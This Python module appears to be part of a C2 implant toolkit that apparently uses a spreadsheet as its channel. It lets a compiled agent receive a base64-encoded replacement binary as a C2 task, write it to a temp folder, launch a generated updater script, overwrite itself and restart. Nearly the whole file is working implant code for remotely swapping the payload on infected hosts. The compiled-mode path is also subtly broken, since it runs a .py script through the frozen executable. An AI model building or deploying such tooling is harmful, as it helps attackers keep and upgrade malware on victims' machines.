"""
Self-update mechanism for standalone compiled agents
Works with PyInstaller executables

This allows updating the compiled binary itself
"""
import os
import sys
import subprocess
import tempfile
import hashlib
import base64
from pathlib import Path


class StandaloneSelfUpdater:
    """Self-update for compiled executables"""

    def __init__(self):
        """Initialize standalone updater"""
        # Detect if running as compiled or script
        self.is_compiled = getattr(sys, 'frozen', False)

        if self.is_compiled:
            # Running as PyInstaller executable
            self.executable_path = sys.executable
            self.update_strategy = 'replace_binary'
        else:
            # Running as Python script (fallback to standard updater)
            self.executable_path = sys.argv[0]
            self.update_strategy = 'replace_script'

        self.temp_dir = Path(tempfile.gettempdir()) / 'aptsheet_update'
        self.temp_dir.mkdir(exist_ok=True)

    def download_update(self, update_binary: bytes, expected_hash: str = None) -> tuple[bool, str]:
        """
        Download new binary from C2

        Args:
            update_binary: New executable bytes
            expected_hash: Expected SHA256 hash

        Returns:
            (success, message)
        """
        try:
            # Verify hash if provided
            if expected_hash:
                actual_hash = hashlib.sha256(update_binary).hexdigest()
                if actual_hash != expected_hash:
                    return False, f"Hash mismatch: expected {expected_hash[:8]}, got {actual_hash[:8]}"

            # Save to temp file
            update_path = self.temp_dir / 'agent_update'
            with open(update_path, 'wb') as f:
                f.write(update_binary)

            # Make executable (Unix)
            if os.name != 'nt':
                os.chmod(update_path, 0o755)

            print(f"[+] Update downloaded: {update_path}")
            print(f"[+] Size: {len(update_binary) / (1024*1024):.2f} MB")
            print(f"[+] Hash: {hashlib.sha256(update_binary).hexdigest()[:16]}...")

            return True, str(update_path)

        except Exception as e:
            return False, f"Download failed: {e}"

    def create_backup(self) -> bool:
        """Backup current executable"""
        try:
            backup_path = f"{self.executable_path}.backup"

            # Copy current executable
            with open(self.executable_path, 'rb') as src:
                with open(backup_path, 'wb') as dst:
                    dst.write(src.read())

            print(f"[+] Backup created: {backup_path}")
            return True

        except Exception as e:
            print(f"[!] Backup failed: {e}")
            return False

    def apply_update(self, update_path: str) -> tuple[bool, str]:
        """
        Apply the update

        For compiled binaries, we need a special strategy:
        1. Write update script to temp
        2. Execute update script
        3. Update script replaces binary and restarts

        Returns:
            (success, message)
        """
        if not os.path.exists(update_path):
            return False, "Update file not found"

        try:
            # Create backup
            if not self.create_backup():
                return False, "Backup failed"

            if self.is_compiled:
                # Compiled executable - use updater script
                return self._update_compiled(update_path)
            else:
                # Python script - direct replace
                return self._update_script(update_path)

        except Exception as e:
            return False, f"Update failed: {e}"

    def _update_compiled(self, update_path: str) -> tuple[bool, str]:
        """
        Update compiled binary

        Strategy:
        1. Create updater script
        2. Launch updater script
        3. Exit current process
        4. Updater waits, replaces binary, restarts
        """
        # Create updater script
        updater_script = self._create_updater_script(update_path)

        print(f"[*] Launching updater script...")
        print(f"[*] Current process will exit")
        print(f"[*] Updated agent will restart automatically")

        # Launch updater
        if os.name == 'nt':
            # Windows
            subprocess.Popen([sys.executable, updater_script], creationflags=subprocess.CREATE_NEW_CONSOLE)
        else:
            # Unix
            subprocess.Popen([sys.executable, updater_script])

        # Give updater time to start
        import time
        time.sleep(1)

        # Exit current process
        print(f"[+] Update initiated, exiting...")
        sys.exit(0)

    def _create_updater_script(self, update_path: str) -> str:
        """Create temporary updater script"""
        updater_code = f'''
import os
import sys
import time
import shutil
from pathlib import Path

# Wait for main process to exit
time.sleep(3)

# Paths
old_executable = r"{self.executable_path}"
new_executable = r"{update_path}"
backup_path = old_executable + ".backup"

try:
    # Replace binary
    print("[*] Applying update...")

    if os.path.exists(old_executable):
        # Backup already created by main process
        os.remove(old_executable)

    # Copy new binary
    shutil.copy2(new_executable, old_executable)

    # Make executable (Unix)
    if os.name != 'nt':
        os.chmod(old_executable, 0o755)

    print("[+] Update applied successfully")
    print("[*] Restarting agent...")

    # Restart agent
    os.execv(old_executable, [old_executable])

except Exception as e:
    print(f"[!] Update failed: {{e}}")

    # Try to restore backup
    if os.path.exists(backup_path):
        print("[*] Restoring backup...")
        try:
            shutil.copy2(backup_path, old_executable)
            print("[+] Backup restored")

            # Restart with backup
            os.execv(old_executable, [old_executable])
        except:
            print("[!] Failed to restore backup")

    sys.exit(1)
'''

        updater_path = self.temp_dir / 'updater.py'
        with open(updater_path, 'w') as f:
            f.write(updater_code)

        return str(updater_path)

    def _update_script(self, update_path: str) -> tuple[bool, str]:
        """Update Python script (fallback)"""
        try:
            # Simple replace
            with open(update_path, 'r') as src:
                new_code = src.read()

            with open(self.executable_path, 'w') as dst:
                dst.write(new_code)

            return True, "Script updated successfully"

        except Exception as e:
            return False, f"Script update failed: {e}"

    def rollback(self) -> tuple[bool, str]:
        """Rollback to backup"""
        backup_path = f"{self.executable_path}.backup"

        if not os.path.exists(backup_path):
            return False, "No backup found"

        try:
            with open(backup_path, 'rb') as src:
                with open(self.executable_path, 'wb') as dst:
                    dst.write(src.read())

            return True, "Rolled back to backup"

        except Exception as e:
            return False, f"Rollback failed: {e}"

    def get_current_version(self) -> str:
        """Get hash of current binary"""
        try:
            with open(self.executable_path, 'rb') as f:
                return hashlib.sha256(f.read()).hexdigest()
        except:
            return None


def integrate_with_agent():
    """
    Integration code to add to agent.py

    This allows compiled agents to self-update
    """
    integration_code = '''
# === Standalone Self-Update Integration ===
from builder.self_update_standalone import StandaloneSelfUpdater

def check_and_apply_update(sheet_manager, agent_id):
    """Check for binary updates from C2"""
    try:
        # Check for update task
        tasks = sheet_manager.get_pending_tasks()

        for task in tasks:
            if task.get('Command') == 'binary_update':
                print("[*] Binary update detected")

                # Parse update data
                # Format: "hash|base64_encoded_binary"
                args = task.get('Args', '')
                if '|' not in args:
                    continue

                expected_hash, encoded_binary = args.split('|', 1)

                # Decode binary
                new_binary = base64.b64decode(encoded_binary.encode())

                # Initialize updater
                updater = StandaloneSelfUpdater()

                # Download update
                success, msg = updater.download_update(new_binary, expected_hash)
                if not success:
                    print(f"[!] Update download failed: {msg}")
                    continue

                # Apply update (this will restart the agent)
                success, msg = updater.apply_update(msg)
                # If we reach here, something went wrong
                print(f"[!] Update failed: {msg}")

    except Exception as e:
        print(f"[!] Update check error: {e}")

# Add to agent main loop
# check_and_apply_update(sheet_manager, agent_id)
# === End Self-Update Integration ===
'''
    return integration_code


if __name__ == '__main__':
    print("=== Standalone Self-Update System ===\n")

    updater = StandaloneSelfUpdater()

    print(f"Running mode: {'Compiled' if updater.is_compiled else 'Script'}")
    print(f"Executable: {updater.executable_path}")
    print(f"Strategy: {updater.update_strategy}")

    current_version = updater.get_current_version()
    if current_version:
        print(f"Current version hash: {current_version[:16]}...")

    print("\n[*] Update workflow for compiled agents:")
    print("  1. C2 creates 'binary_update' task with new executable")
    print("  2. Agent detects update task")
    print("  3. Agent downloads new binary")
    print("  4. Agent creates backup of current binary")
    print("  5. Agent launches updater script")
    print("  6. Agent exits")
    print("  7. Updater replaces binary")
    print("  8. Updater restarts agent with new binary")

    print("\n[*] Task format:")
    print("  Command: binary_update")
    print("  Args: <sha256_hash>|<base64_encoded_binary>")

    print("\n⚠️  IMPORTANT:")
    print("  • New binary must be for the same platform")
    print("  • Binary should be tested before deployment")
    print("  • Backup is automatically created")
    print("  • Failed updates can be rolled back")
